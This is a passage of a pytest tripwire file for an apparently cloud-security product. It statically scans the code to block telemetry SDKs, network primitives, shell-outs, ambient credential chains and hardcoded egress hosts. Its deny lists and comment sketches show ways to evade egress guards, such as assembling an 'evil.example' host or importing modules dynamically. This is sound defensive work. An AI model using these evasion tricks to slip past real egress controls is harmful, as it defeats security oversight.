"""Phase-4 Slice-2 · B1 — the zero-telemetry TRIPWIRE.

MonitorCloud makes ZERO telemetry / analytics / phone-home / update-check calls. Every
egress is either an AWS API (boto3) or an operator-configured, opt-in, injected seam
pointed at the operator's OWN resources (see NETWORK.md). This test locks that in: it
fails the moment someone adds a telemetry SDK, a network primitive outside the two
allowlisted files, a hardcoded non-AWS/non-connector egress host, or loosens the SSRF/
TLS guards. Pure stdlib + pytest; reads source, touches no network.

Sections A-E are about EGRESS: what MonitorCloud sends. Section F is about INGEST: what
MonitorCloud is allowed to absorb in the first place. That distinction was invisible
while every ingest source was a config API, and it stops being invisible the moment
an AI detection plane exists, because the interesting fields in that plane are the
customer's prompts. A guard that only watches the exit is satisfied by a product that
reads prompt text into its own graph and then hands it to a customer-configured Jira
connector -- egress the operator asked for, carrying content they never agreed to
share. Sections A-E would pass that build green. Section F is why they no longer do.

Section H is the Plane B scan runner (docs/ACCUKNOX_PARITY_PLAN.md §4 and §8: "Plane B
and Plane C must pass the same tripwire, extended with Section H"): a process the
customer runs, which must start engines and post to the hub, held to exactly those two
acts in exactly two functions, and never imported by anything the hub runs.
"""
import ast
import functools
import glob
import os
import re

import pytest

from _layout import module_path
from engine import cnapp_signals
import _source_cache as SC                                                # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


# trees that are not shipped application code (or are the test/build tooling itself)
_EXCLUDE_DIRS = ("tests", "frontend", "deploy", "docs", "scratchpad", "reports",
                 "evidence", "__pycache__", ".venv", ".git", ".pytest_cache")


@functools.lru_cache(maxsize=None)
def _app_modules():
    """Every application module MonitorCloud ships — recursively, so a telemetry call cannot
    hide in a subpackage (e.g. scripts/) or a future package layout. Only genuinely non-app
    trees are excluded."""
    out = []
    for f in glob.glob(os.path.join(ROOT, "**", "*.py"), recursive=True):
        rel = os.path.relpath(f, ROOT)
        if rel.split(os.sep)[0] in _EXCLUDE_DIRS:
            continue
        out.append(f)
    return sorted(out)


@functools.lru_cache(maxsize=None)
def _src(path):
    return SC.text(path)

@functools.lru_cache(maxsize=None)
def _tree(path):
    """Each source file parsed once per run and shared by every test here: the tests only
    walk the tree, and re-parsing the whole repository per test was most of their time."""
    return SC.tree(path)


# ── A. no telemetry / analytics / crash-reporter SDKs ─────────────────────────
_TELEMETRY_SDKS = ("sentry_sdk", "sentry", "posthog", "mixpanel", "segment",
                   "amplitude", "datadog", "ddtrace", "newrelic", "bugsnag",
                   "rollbar", "opentelemetry", "analytics", "statsd")


def test_no_telemetry_sdk_imports():
    offenders = []
    for f in _app_modules():
        for node in ast.walk(_tree(f)):
            # _imported_modules sees importlib.import_module("sentry_sdk") as well (R-59)
            for n in {m.split(".")[0] for m in _imported_modules(node)}:
                if n in _TELEMETRY_SDKS:
                    offenders.append(f"{os.path.basename(f)}: import {n}")
    assert offenders == [], f"telemetry/analytics SDK imported: {offenders}"


# ── B. network primitives are confined to the two allowlisted egress files ────
# The ONLY files permitted to import a socket-touching primitive. Adding a new file to
# this set is the signal that forces a security review (update NETWORK.md too).
# aws_layer_fetch.py: the ECR layer-blob GET seam (HTTPS + *.amazonaws.com only, byte-capped,
# opt-in behind --side-scan-images + the CnappImageLayerPull grant). See test_layer_fetch.py.
# Batch 6 GENERALIZED this same file to non-AWS OCI registries (registry_request / registry_blob_get,
# per-call host allowlist) — the allowlist does NOT grow: all registry egress stays in this one file.
# The pull ADAPTERS (aws_registry_oci / aws_registry_connectors) are PURE — they take injected seams
# and must NEVER appear here (test_registry_modules_are_pure pins that).
# aws_vulnfeed_fetch.py: the OPT-IN, off-by-default live fetch of PUBLIC vuln feeds (CISA KEV /
# FIRST.org EPSS / OSV) that backs the "update signatures" button. It is INGRESS of public data,
# never telemetry — nothing about the estate leaves — but it IS a new egress destination, so it
# reuses aws_layer_fetch's hardened primitive (https-only, per-call host allowlist re-checked on
# redirect, SSRF-guarded, byte-capped, TLS-verified) and is dormant unless CNAPP_VULNDB_LIVE_FETCH=1.
# Its three default hosts are pinned in _ALLOWED_HOSTS below. See test_vulnfeed_fetch.py + NETWORK.md.
EGRESS_ALLOWLIST = {"aws_kube.py", "cnapp_connectors.py", "aws_layer_fetch.py",
                    "aws_vulnfeed_fetch.py"}
#: PLANE B: processes the CUSTOMER runs, never the hub. They are not in EGRESS_ALLOWLIST,
#: which is the HUB's egress and stays pinned by D12; the plan's rule for Plane B is that
#: "the hub gains no egress", and Section H proves the hub cannot reach these files. Each
#: entry is held by Section H to its declared primitives inside its declared functions.
#: Growing this is a decision, like growing EGRESS_ALLOWLIST.
PLANE_B_PROCESSES = {
    "cnapp_scan_runner.py":
        "the overwatch-scan orchestrator (P1.1/P1.4): starts the pinned engines "
        "(subprocess, argument lists, in _default_exec) and posts each document once to "
        "the operator's own hub (urllib.request + ssl, HTTPS only, no redirect, in "
        "_default_post). Runs in the customer's CI from deploy/scan-runner; NETWORK.md, "
        "Plane B.",
    "cnapp_ctl.py":
        "overwatchctl, the platform CLI (P10.2): the operator runs it against their own "
        "hub's API (urllib.request + ssl, HTTPS only, TLS verified, no redirect, a size cap "
        "and a deadline, in _default_request). It starts no process. NETWORK.md, Plane B.",
    "cnapp_cluster_runner.py":
        "the in-cluster runner (P2.4/P5.7): from INSIDE the customer's cluster, TLS "
        "handshakes to the cluster's own Service addresses (socket + ssl, in "
        "_default_tls_probe), two documented GETs to an AI inference server (http.client "
        "+ ssl, in _default_http_get), and one POST per batch to the operator's own hub "
        "(urllib.request + ssl, HTTPS only, no redirect, in _default_post). Runs from "
        "deploy/helm/overwatch-cluster-runner; NETWORK.md, Plane B.",
}
# urllib.parse / urllib.error are NOT network I/O (string ops / exception types) and are
# allowed anywhere; the real egress primitives are these (client + server + mail/ftp/rpc +
# 3rd-party http + shell-out via subprocess):
#
# asyncio is a scheduler as well as a network stack, so importing it is not egress; its
# socket primitives are, however they are reached (review 2026-11-09, R-59: the sweep
# omitted asyncio altogether).
_ASYNCIO_NET = ("open_connection", "open_unix_connection", "start_server",
                "start_unix_server")
_EGRESS_MODULES = {"urllib.request", "http.client", "http.server", "socket", "ssl",
                   "requests", "httpx", "aiohttp", "urllib3", "websockets",
                   "smtplib", "ftplib", "poplib", "telnetlib", "xmlrpc.client",
                   "subprocess"} | {f"asyncio.{n}" for n in _ASYNCIO_NET}
#: An event loop's own socket methods. A loop is an object, not a module, so these are
#: matched on the receiver: a loop fetched inline (``asyncio.get_running_loop().X``), a
#: name bound from a loop getter, or a name that says it is one (``loop``, ``self._loop``).
_LOOP_NET = frozenset({"create_connection", "create_datagram_endpoint", "create_server",
                       "create_unix_connection", "create_unix_server",
                       "connect_accepted_socket", "sock_connect", "sock_sendto",
                       "getaddrinfo", "getnameinfo"})
_LOOP_GETTERS = frozenset({"get_event_loop", "get_running_loop", "new_event_loop"})
#: The calls that import a module named by a string.
_DYNAMIC_IMPORTERS = frozenset({"import_module", "__import__"})


def _func_name(call):
    f = call.func
    return f.id if isinstance(f, ast.Name) else f.attr if isinstance(f, ast.Attribute) else None


def _const_str(node):
    return node.value if isinstance(node, ast.Constant) and isinstance(node.value, str) \
        else None


def _dynamic_import(node):
    """``(names imported, the module the call returns)`` for an import by a CONSTANT name:
    ``importlib.import_module("socket")``, ``__import__("urllib", fromlist=["request"])``
    (which imports ``urllib.request`` and returns ``urllib``). ``([], None)`` otherwise —
    a name computed at run time is beyond a static sweep (see the residuals below)."""
    if not (isinstance(node, ast.Call) and node.args
            and _func_name(node) in _DYNAMIC_IMPORTERS):
        return [], None
    mod = _const_str(node.args[0])
    if not mod or mod.startswith("."):
        return [], None
    if _func_name(node) == "import_module":
        return [mod], mod
    fromlist = next((k.value for k in node.keywords if k.arg == "fromlist"),
                    node.args[3] if len(node.args) > 3 else None)
    subs = [s for s in map(_const_str, getattr(fromlist, "elts", ())) if s]
    returned = mod if fromlist is not None else mod.split(".")[0]
    return [mod] + [f"{mod}.{s}" for s in subs], returned


def _imported_modules(node):
    """The dotted module names a node imports. Reconstructs the child for the
    ``from urllib import request`` form (node.module='urllib' + name='request' ->
    'urllib.request') so it can't slip past a dotted-name allowlist, and reads an import
    by a constant string (``importlib.import_module("socket")``, ``__import__(...)``) as
    the import it is (review 2026-11-09, R-59)."""
    if isinstance(node, ast.Import):
        return [a.name for a in node.names]
    if isinstance(node, ast.ImportFrom) and node.module:
        return [node.module] + [f"{node.module}.{a.name}" for a in node.names]
    return _dynamic_import(node)[0]


def _is_egress(dotted):
    return any(dotted == m or dotted.startswith(m + ".") for m in _EGRESS_MODULES)


def _module_aliases(tree):
    """name -> the dotted module or object an import binds it to, from every import in the
    module (any scope): ``import urllib.parse`` binds ``urllib``, ``import asyncio as aio``
    binds ``aio``, ``from os import system`` binds ``system`` to ``os.system``, and
    ``s = importlib.import_module("socket")`` binds ``s``."""
    out = {}
    for n in ast.walk(tree):
        if isinstance(n, ast.Import):
            for a in n.names:
                out[a.asname or a.name.split(".")[0]] = a.name if a.asname else \
                    a.name.split(".")[0]
        elif isinstance(n, ast.ImportFrom) and n.module and not n.level:
            for a in n.names:
                if a.name != "*":
                    out[a.asname or a.name] = f"{n.module}.{a.name}"
        elif isinstance(n, ast.Assign) and len(n.targets) == 1 and \
                isinstance(n.targets[0], ast.Name) and _dynamic_import(n.value)[1]:
            out[n.targets[0].id] = _dynamic_import(n.value)[1]
    return out


def _dotted(node, aliases):
    """The dotted name an Attribute chain or Name resolves to through the module's imports,
    or None when its root is not an imported module (a local called ``requests`` is not
    the requests package)."""
    parts = []
    while isinstance(node, ast.Attribute):
        parts.append(node.attr)
        node = node.value
    if isinstance(node, ast.Name) and node.id in aliases:
        base = aliases[node.id]
    elif _dynamic_import(node)[1]:
        base = _dynamic_import(node)[1]
    else:
        return None
    return ".".join([base] + parts[::-1])


def _is_loop(node, loops):
    """Is ``node`` an event loop: fetched inline, bound from a loop getter, or so named."""
    if isinstance(node, ast.Call):
        return _func_name(node) in _LOOP_GETTERS
    name = node.id if isinstance(node, ast.Name) else \
        node.attr if isinstance(node, ast.Attribute) else ""
    return name in loops or "loop" in name.lower()


def network_primitives_in(src):
    """Every way ``src`` reaches a network primitive, as sorted ``(line, what)`` pairs:

      * a static import of one (``import socket``, ``from urllib import request``);
      * an import of one by a constant string (``importlib.import_module("socket")``,
        ``__import__("http.client")``);
      * one reached through its parent package (``import urllib.parse`` then
        ``urllib.request.urlopen``), or through a dynamic import's return value;
      * asyncio's socket primitives (``asyncio.open_connection``, ``start_server``) and
        an event loop's (``loop.create_connection``, ``create_datagram_endpoint``).

    Public: the real modules and the evasion snippets of review 2026-11-09 (R-59) are
    checked through this one function, so the sweep and the proof it works cannot drift.

    It is a tripwire, not a sandbox. Not seen: a module or attribute name computed at run
    time (``getattr(importlib, "import_" + "module")``), a loop handed in under a name
    that does not say so, and a primitive reached through a third-party object (a cloud
    SDK, which B2 confines instead)."""
    tree = ast.parse(src)
    aliases = _module_aliases(tree)
    loops = {t.id for n in ast.walk(tree) if isinstance(n, ast.Assign)
             and isinstance(n.value, ast.Call) and _func_name(n.value) in _LOOP_GETTERS
             for t in n.targets if isinstance(t, ast.Name)}
    found = set()
    for node in ast.walk(tree):
        line = getattr(node, "lineno", 0)
        for m in _imported_modules(node):
            if _is_egress(m):
                found.add((line, m))
        if isinstance(node, (ast.Attribute, ast.Name)):
            dotted = _dotted(node, aliases)
            if dotted and _is_egress(dotted):
                found.add((line, dotted))
        if isinstance(node, ast.Attribute) and node.attr in _LOOP_NET and \
                _is_loop(node.value, loops):
            found.add((line, f"<event loop>.{node.attr}"))
    return sorted(found)


def test_network_primitives_are_allowlisted():
    offenders = {}
    for f in _app_modules():
        base = os.path.basename(f)
        if base in EGRESS_ALLOWLIST or base in PLANE_B_PROCESSES:   # Plane B: Section H
            continue
        found = network_primitives_in(_src(f))
        if found:
            offenders[os.path.relpath(f, ROOT)] = found
    assert offenders == {}, (
        f"network primitive(s) outside EGRESS_ALLOWLIST {sorted(EGRESS_ALLOWLIST)}: "
        f"{offenders} — every egress must be an operator-opt-in injected seam (see NETWORK.md)")


# ── B2. cloud SDKs are confined too ────────────────────────────────────────────
# A cloud SDK is a network primitive that the import check above cannot see: it imports
# requests/urllib3/grpc INSIDE site-packages, so `import azure.mgmt.compute` in an app
# module passes test_network_primitives_are_allowlisted while adding a new egress
# destination and the SDK's own background calls (instance discovery, metadata probes).
# boto3/botocore are the sanctioned AWS transport (NETWORK.md). D15 (docs/DECISIONS.md)
# admits each other provider's OFFICIAL SDK — but only inside that provider's own
# modules, providers/<prefix>*.py, so the scan core (engine/hub/store) stays pure.
#: provider -> (module prefix in providers/, SDK top-level packages, SDK package prefixes).
#: Frozen by test_cloud_sdk_map_is_pinned: a new package or a new home is a D15 amendment.
PROVIDER_SDKS = {
    "azure": ("azure_", ("azure", "msal", "msgraph"), ()),
    "gcp": ("gcp_", ("google", "googleapiclient"), ()),
    "oracle": ("oracle_", ("oci",), ()),
    "alibaba": ("ali_", ("oss2",), ("alibabacloud_", "aliyunsdk")),
}
#: SDKs no provider may import. kubernetes: aws_kube's GET-only CA-pinned transport stays,
#: and the client loads kubeconfigs + runs exec plugins, which the roadmap refuses.
_REFUSED_SDKS = {"kubernetes", "msrest", "msrestazure", "openstack", "ibm_cloud_sdk_core",
                 "ibm_boto3", "tencentcloud", "huaweicloudsdkcore", "digitalocean",
                 "linode_api4"}
_REFUSED_SDK_PREFIXES = ("huaweicloudsdk",)


def _sdk_owner(top: str):
    """The provider whose SDK ``top`` is, 'refused' for a refused SDK, else None."""
    if top in _REFUSED_SDKS or top.startswith(_REFUSED_SDK_PREFIXES):
        return "refused"
    for provider, (_, names, prefixes) in PROVIDER_SDKS.items():
        if top in names or (prefixes and top.startswith(prefixes)):
            return provider
    return None


def _may_import(provider: str, path: str) -> bool:
    if provider == "refused":
        return False
    rel = os.path.relpath(path, ROOT).replace(os.sep, "/")
    layer, _, base = rel.partition("/")
    return layer == "providers" and "/" not in base and \
        base.startswith(PROVIDER_SDKS[provider][0])


def test_cloud_sdk_imports_are_confined():
    offenders = []
    for f in _app_modules():
        for node in ast.walk(_tree(f)):
            for m in _imported_modules(node):
                owner = _sdk_owner(m.split(".")[0])
                if owner and not _may_import(owner, f):
                    offenders.append(f"{os.path.relpath(f, ROOT)}: import {m} ({owner})")
    assert offenders == [], (
        f"cloud SDK imported outside its provider's modules: {sorted(set(offenders))}. An "
        f"SDK is an egress the primitive check cannot see; D15 confines each one to "
        f"providers/<prefix>*.py. Amend D15 (docs/DECISIONS.md) and NETWORK.md first.")


def test_cloud_sdk_map_is_pinned():
    """The map itself is pinned, so a package cannot arrive in the same commit as the
    import it excuses (the gap test_d12_the_egress_allowlist_is_pinned closed for files)."""
    assert PROVIDER_SDKS == {
        "azure": ("azure_", ("azure", "msal", "msgraph"), ()),
        "gcp": ("gcp_", ("google", "googleapiclient"), ()),
        "oracle": ("oracle_", ("oci",), ()),
        "alibaba": ("ali_", ("oss2",), ("alibabacloud_", "aliyunsdk")),
    }, "the provider-SDK map changed. That is a D15 amendment: record it in docs/DECISIONS.md first."
    doc = _src(os.path.join(ROOT, "docs", "DECISIONS.md"))
    assert "## D15 " in doc and "CONFINED PER PROVIDER" in doc, "D15 is not on record"


def test_sdk_confinement_is_not_vacuous():
    """A guard that cannot fail is a comment. Prove the rule bites on each provider."""
    eng = os.path.join(ROOT, "engine", "aws_graph.py")
    for provider, (prefix, names, prefixes) in PROVIDER_SDKS.items():
        top = names[0] if names else prefixes[0] + "x"
        assert _sdk_owner(top) == provider
        assert not _may_import(provider, eng), f"{provider} SDK would be allowed in engine/"
        assert _may_import(provider, os.path.join(ROOT, "providers", prefix + "client.py"))
        other = next(p for p in PROVIDER_SDKS if p != provider)
        assert not _may_import(provider, os.path.join(
            ROOT, "providers", PROVIDER_SDKS[other][0] + "client.py")), \
            f"{provider} SDK would be allowed in {other}'s modules"
    assert _sdk_owner("kubernetes") == "refused"
    assert _sdk_owner("boto3") is None and _sdk_owner("botocore") is None


#: D15 rule 2: ambient credential chains read whatever identity the HOST has (and some
#: probe a metadata server to find one). Every credential must come from the connection.
_AMBIENT_CREDENTIALS = {"DefaultAzureCredential", "AzureCliCredential",
                        "AzurePowerShellCredential", "AzureDeveloperCliCredential",
                        "InteractiveBrowserCredential", "DeviceCodeCredential",
                        "SharedTokenCacheCredential", "VisualStudioCodeCredential",
                        "DefaultCredentialsProvider"}


def test_no_ambient_cloud_credentials():
    offenders = []
    for f in _app_modules():
        for node in ast.walk(_tree(f)):
            name = (node.id if isinstance(node, ast.Name) else
                    node.attr if isinstance(node, ast.Attribute) else None)
            if name in _AMBIENT_CREDENTIALS:
                offenders.append(f"{os.path.relpath(f, ROOT)}: {name}")
            # google.auth.default() — the ADC chain, including the GCE metadata probe
            if (isinstance(node, ast.Attribute) and node.attr == "default"
                    and isinstance(node.value, ast.Attribute) and node.value.attr == "auth"
                    and isinstance(node.value.value, ast.Name)
                    and node.value.value.id == "google"):
                offenders.append(f"{os.path.relpath(f, ROOT)}: google.auth.default")
            if isinstance(node, ast.ImportFrom) and node.module == "google.auth" and \
                    any(a.name == "default" for a in node.names):
                offenders.append(f"{os.path.relpath(f, ROOT)}: from google.auth import default")
    assert offenders == [], (
        f"ambient cloud credential chain used: {sorted(set(offenders))}. D15 rule 2: build "
        f"every credential from the connection's secret-ref or federated material.")


_SHELL_OUTS = ("os.system", "os.popen")


def shell_outs_in(src):
    """The shell-outs ``src`` calls, resolved through its imports, so ``from os import
    system`` and ``import os as o`` are seen as well as ``os.system`` (review 2026-11-09,
    R-59's probe)."""
    tree = ast.parse(src)
    aliases = _module_aliases(tree)
    return sorted({(n.lineno, _dotted(n.func, aliases)) for n in ast.walk(tree)
                   if isinstance(n, ast.Call) and _dotted(n.func, aliases) in _SHELL_OUTS})


def test_no_shell_out_egress():
    """No module shells out (os.system / os.popen) — a curl/wget subprocess would be an
    egress the import-allowlist can't see. (subprocess imports are caught above.)"""
    offenders = {os.path.relpath(f, ROOT): shell_outs_in(_src(f)) for f in _app_modules()}
    offenders = {f: calls for f, calls in offenders.items() if calls}
    assert offenders == {}, (f"shell-out(s) {offenders} — a shell-out is a potential egress "
                             f"the guard cannot inspect")


# ── C. no hardcoded non-AWS / non-connector egress host ───────────────────────
# Every hardcoded host that appears in a URL literal, each justified. A NEW host here
# fails the test until it is reviewed + added (a CDN / update-check / analytics endpoint
# would trip this). AWS suffixes cover regional endpoints (sts.<region>.amazonaws.com …).
_AWS_SUFFIXES = ("amazonaws.com", "aws.amazon.com")
_ALLOWED_HOSTS = {
    # AWS console / sign-in (onboarding launch URLs) + STS endpoint prefix
    "console.aws.amazon.com", "signin.aws.amazon.com", "sts.",
    # operator opt-in connector renderer targets (only hit when that connector is enabled)
    "slack.com", "events.pagerduty.com", "events.eu.pagerduty.com",
    # GitHub Issues connector default API (P0.1); GitHub Enterprise Server replaces it with
    # the operator's own api_url. Reached only when a github connector is enabled. Also the
    # SCM integration's GitHub App API (P1.5 / P1.6, hub/cnapp_scm.py).
    "api.github.com",
    # The SCM integration (P1.5 / P1.6, hub/cnapp_scm.py): GitLab.com and Bitbucket Cloud's
    # APIs, reached only once a workspace creates a connection for that provider, through
    # cnapp_connectors.default_http_post (HTTPS only, SSRF guard, no cross-host redirect),
    # to start the customer's own pipeline and decorate its pull request. A GitLab
    # self-managed server replaces gitlab.com with the connection's own api_url. NETWORK.md.
    "gitlab.com", "api.bitbucket.org",
    # defensive literal (BLOCKED by the SSRF guard), placeholders, and self-references
    # IMDS — blocked in _is_blocked_host and never a connector destination. Its one use as a
    # destination is providers/azure_client.MarketplaceMeteringClient: an Azure Kubernetes
    # app's token for its OWN managed identity (named by client id) — the only authentication
    # Microsoft documents for Marketplace metering. Opt-in, off by default (P0.8, NETWORK.md).
    "169.254.169.254",
    "overwatch.local",          # sample/placeholder host
    "json.schemastore.org",     # SARIF $schema IDENTIFIER written into output, never fetched
    "github.com",               # this tool's own repo URL in SARIF helpUri/informationUri
    # OPT-IN live vuln-signature feeds (aws_vulnfeed_fetch; off unless CNAPP_VULNDB_LIVE_FETCH=1).
    # PUBLIC data INGRESS only — the same three feeds scripts/build_vulndb_bundle.sh already
    # curls on a build host — fetched HTTPS-only behind the per-call host allowlist + SSRF guard.
    "www.cisa.gov",                                     # CISA Known Exploited Vulnerabilities (KEV)
    "epss.empiricalsecurity.com",                       # FIRST.org EPSS scores (moved off epss.cyentia.com)
    "osv-vulnerabilities.storage.googleapis.com",       # OSV bulk per-ecosystem archives
    "services.nvd.nist.gov",                            # NVD CVE API 2.0 (CVSS/CWE/description enrichment)
    "cwe.mitre.org",                                    # MITRE CWE weakness catalogue (id -> name)
    # OPT-IN marketplace usage metering (P0.8; hub/cnapp_marketplace_metering). Each is the
    # hub's OWN billing call to the ONE marketplace it was bought through, off unless that
    # marketplace's billing identity is configured (three gates, cnapp_worker). Carries a
    # count of accounts/scopes under management and nothing about the estate. NETWORK.md.
    "marketplaceapi.microsoft.com",     # Azure Marketplace Metering Service (azure_client)
    "servicecontrol.googleapis.com",    # Google Service Control services.check/report (gcp_client)
    "oauth2.googleapis.com",            # the reporting key's token endpoint, pinned (gcp_client)
    # OPT-IN inbound code-scanner pulls (AccuKnox parity P1.9; hub/cnapp_scanner_pull through
    # cnapp_connectors.default_http_post). INGRESS of the operator's OWN findings, read-only
    # GETs, reached only when an operator creates AND enables a sonarqube / snyk connector
    # with its own token. A self-hosted SonarQube Server is the operator's base_url, judged
    # by the SSRF guard; these are the SaaS defaults. NETWORK.md, D31.
    "sonarcloud.io",                    # SonarQube Cloud Web API (edition: cloud)
    "api.snyk.io", "api.us.snyk.io",    # Snyk REST API, SNYK-US-01 / SNYK-US-02
    "api.eu.snyk.io", "api.au.snyk.io",  # Snyk REST API, SNYK-EU-01 / SNYK-AU-01
    "semgrep.dev",                      # Semgrep AppSec Platform API (its OpenAPI's host)
}


def test_inbound_scanner_hosts_are_declared():
    """The Snyk regional hosts sit in a table as BARE host names (the URL is assembled from
    the region at request time), which the URL sweep below cannot see. Pinned here instead:
    every host an inbound scanner connector can reach is declared, and no other."""
    from urllib.parse import urlsplit
    from hub import cnapp_connectors as cc
    hosts = set(cc.SNYK_API_HOSTS.values()) | {urlsplit(cc.SONARCLOUD_URL).hostname,
                                                cc.SEMGREP_API_HOST}
    assert hosts <= _ALLOWED_HOSTS, hosts - _ALLOWED_HOSTS
    assert hosts == {"sonarcloud.io", "api.snyk.io", "api.us.snyk.io", "api.eu.snyk.io",
                     "api.au.snyk.io", "semgrep.dev"},         "an inbound scanner host changed: update NETWORK.md"


def _host_ok(host):
    """``*.example.com`` is a host whose first labels the source leaves open and whose
    domain it fixes (``f"https://{tenant}.example.com"``): the fixed domain is judged."""
    if host.startswith("*."):
        return _host_ok(host[2:])
    return (host in _ALLOWED_HOSTS or host.endswith(_AWS_SUFFIXES)
            or host in ("", "...") or host.startswith(("127.", "localhost")))


#: XML namespace URIs are IDENTIFIERS, not endpoints — nothing dereferences them, and
#: an SVG without its namespace does not render. Matched on the FULL URI rather than
#: the host, so `www.w3.org` remains forbidden as an egress target while
#: `http://www.w3.org/2000/svg` is understood for what it is.
#:
#: The distinction has to live here rather than in _ALLOWED_HOSTS: putting w3.org
#: there would assert "we may connect to this", which is exactly the claim this test
#: exists to prevent anyone making by accident.
_XML_NAMESPACES = (
    "http://www.w3.org/2000/svg",            # aws_qr.to_svg
    "http://www.w3.org/1999/xhtml",
    "http://www.w3.org/XML/1998/namespace",
    # engine/cnapp_docx (P0.6 DOCX reports): the Open Packaging Conventions and
    # WordprocessingML namespaces, and the relationship TYPES a .docx names its parts by.
    # ECMA-376 spells them as URIs; Word and LibreOffice compare the strings and never
    # dereference them, and a package without them does not open.
    "http://schemas.openxmlformats.org/package/2006/content-types",
    "http://schemas.openxmlformats.org/package/2006/relationships",
    "http://schemas.openxmlformats.org/wordprocessingml/2006/main",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/numbering",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/footer",
)
#: OpenID issuer URLs are IDENTIFIERS too: a federated credential names its issuer, and the
#: scanner compares that string; it never fetches the issuer's discovery document. Matched
#: on the full URI for the same reason as the namespaces above.
_ISSUER_IDENTIFIERS = (
    "https://token.actions.githubusercontent.com",   # azure_federation.unreviewed (path #6)
)
#: OAuth 2.0 scopes (RFC 6749 §3.3) are IDENTIFIERS as well: Google names its scopes as
#: URLs, the client library sends the string in the token request's body to the STS /
#: token host that engine/cnapp_endpoints pins, and nothing ever connects to the scope's
#: own host. Matched on the full URI, like the namespaces and issuers above, so a scope
#: cannot smuggle in a different path or host.
_SCOPE_IDENTIFIERS = (
    "https://www.googleapis.com/auth/cloud-platform.read-only",   # providers/gcp_client.READ_SCOPE
    # providers/gcp_client.DIRECTORY_SCOPE: the Workspace directory read, opt-in per connection
    "https://www.googleapis.com/auth/admin.directory.user.readonly",
    # providers/gcp_client.GROUP_MEMBER_SCOPE: the group membership check, same opt-in
    "https://www.googleapis.com/auth/admin.directory.group.member.readonly",
    # hub/cnapp_connectors._SENTINEL_SCOPES (AccuKnox parity P0.2): the Azure Monitor Logs
    # Ingestion API scope per sovereign cloud, sent in the body of the Entra token request.
    # The token authority comes from engine/cnapp_endpoints; the ingestion host is the
    # operator's own data collection endpoint. Nothing connects to monitor.azure.*.
    "https://monitor.azure.com//.default",
    "https://monitor.azure.us//.default",
    "https://monitor.azure.cn//.default",
    # providers/gcp_client.SERVICECONTROL_SCOPE: Marketplace usage reporting, opt-in (P0.8)
    "https://www.googleapis.com/auth/servicecontrol",
)
#: in-toto and SLSA name their statement and predicate TYPES as URIs (AccuKnox parity P1.8,
#: engine/cnapp_attest): an attestation's ``_type`` and ``predicateType`` are compared
#: against these strings and nothing ever connects to in-toto.io or slsa.dev. Matched on
#: the full URI, like the namespaces above, so neither host becomes reachable.
_TYPE_IDENTIFIERS = (
    "https://in-toto.io/Statement/v0.1",
    "https://in-toto.io/Statement/v1",
    "https://slsa.dev/provenance/v0.2",
    "https://slsa.dev/provenance/v1",
)


_IDENTIFIERS = _XML_NAMESPACES + _ISSUER_IDENTIFIERS + _SCOPE_IDENTIFIERS + _TYPE_IDENTIFIERS

# ── C2. a host assembled from fixed parts is still a hardcoded host ───────────
# The literal sweep reads ``https://host`` in the source text, so a host the source fixes
# but writes in pieces passed it: ``urlunsplit(("https", "evil.example", ...))``,
# ``"https://" + "evil" + ".example"``, ``f"https://{HOST}/x"`` with HOST a constant, and
# ``f"https://{tenant}.evil.example"`` (review 2026-11-09, R-59). These fold every string
# expression the source assembles, with _HOLE for each part it does not fix, and judge the
# host of each URL that comes out. A host that is wholly a variable is the operator's
# configuration, never a constant, and is not judged here.
_HOLE = "\x00"
_URL_BUILDERS = frozenset({"urlunsplit", "urlunparse"})
_URL_RESULTS = frozenset({"SplitResult", "ParseResult"})
_FOLDED_URL = re.compile(r"(?:https?|wss?)://([^/\s\"'<>?#{}()]*)[^\s\"'<>{}()]*")
_FIXED_DOMAIN = re.compile(r"\.[A-Za-z0-9\-]+(?:\.[A-Za-z0-9\-]+)+")


def _hole(s):
    return _HOLE if s is None else s


def _fold(node, consts):
    """The string ``node`` evaluates to, with _HOLE for each part the source does not fix;
    None when it is not a string expression at all."""
    if isinstance(node, ast.Constant):
        return node.value if isinstance(node.value, str) else None
    if isinstance(node, ast.Name):
        return consts.get(node.id)
    if isinstance(node, ast.JoinedStr):
        return "".join(
            v.value if isinstance(v, ast.Constant) else
            _hole(_fold(v.value, consts) if v.conversion == -1 and v.format_spec is None
                  else None)
            for v in node.values)
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        left, right = _fold(node.left, consts), _fold(node.right, consts)
        return None if left is None and right is None else _hole(left) + _hole(right)
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod):
        fmt = _fold(node.left, consts)
        if fmt is None:
            return None
        args = node.right.elts if isinstance(node.right, ast.Tuple) else [node.right]
        try:
            return fmt % tuple(_hole(_fold(a, consts)) for a in args)
        except (TypeError, ValueError, KeyError):
            return re.sub(r"%(?:\([^)]*\))?[-#0 +]*\d*(?:\.\d+)?[a-zA-Z]", _HOLE, fmt)
    if isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
        recv = _fold(node.func.value, consts)
        if recv is None:
            return None
        if node.func.attr == "format":
            try:
                return recv.format(*(_hole(_fold(a, consts)) for a in node.args),
                                   **{k.arg: _hole(_fold(k.value, consts))
                                      for k in node.keywords if k.arg})
            except (IndexError, KeyError, ValueError, AttributeError):
                return re.sub(r"\{[^{}]*\}", _HOLE, recv)
        if node.func.attr == "join" and node.args and \
                isinstance(node.args[0], (ast.List, ast.Tuple)):
            return recv.join(_hole(_fold(e, consts)) for e in node.args[0].elts)
    return None


def _assembled_url(node, consts):
    """``scheme://netloc`` for a URL built from its parts (``urlunsplit``/``urlunparse``,
    ``SplitResult``/``ParseResult``, ``._replace(netloc=...)``), else None."""
    if not isinstance(node, ast.Call):
        return None
    name, kws = _func_name(node), {k.arg: k.value for k in node.keywords if k.arg}
    if name in _URL_BUILDERS and node.args and \
            isinstance(node.args[0], (ast.Tuple, ast.List)) and len(node.args[0].elts) >= 2:
        scheme, netloc = node.args[0].elts[:2]
    elif name in _URL_RESULTS:
        scheme = node.args[0] if node.args else kws.get("scheme")
        netloc = node.args[1] if len(node.args) > 1 else kws.get("netloc")
    elif name == "_replace":
        scheme, netloc = kws.get("scheme"), kws.get("netloc")
    else:
        return None
